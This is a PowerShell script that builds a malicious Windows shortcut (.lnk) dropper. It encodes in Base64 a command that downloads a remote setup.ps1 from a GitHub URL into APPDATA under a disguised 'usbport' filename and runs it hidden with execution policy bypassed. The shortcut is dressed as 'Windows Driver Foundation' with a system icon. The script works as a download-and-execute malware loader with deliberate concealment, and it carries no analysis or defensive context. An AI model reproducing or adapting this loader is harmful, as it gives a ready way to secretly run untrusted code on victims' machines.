# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" 

# ==========================================
# Build the Hidden Execution Command
# ==========================================
# We generate a random RunId and pass it to the PS1
$RandomHex = ([System.Guid]::NewGuid().ToString().Substring(0,4)).ToUpper()

# This is the PowerShell code that will run silently
$Payload = @"
`$ps1Path = "`$env:APPDATA\usbport_$RandomHex.ps1"
Invoke-WebRequest -Uri '$Ps1Url' -OutFile `$ps1Path -UseBasicParsing
Start-Process powershell -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `$ps1Path -RunId $RandomHex' -WindowStyle Hidden
"@

# Encode the payload in Base64 to avoid quoting issues in the shortcut
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Payload)
$Base64 = [Convert]::ToBase64String($Bytes)

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

# Point directly to PowerShell
$Shortcut.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$Shortcut.Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $Base64"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,21" 
$Shortcut.Description = "Windows Driver Foundation"
$Shortcut.WindowStyle = 7 # Minimized (completely hidden)

$Shortcut.Save()

Write-Host "Shortcut generated successfully at: $ShortcutPath" -ForegroundColor Green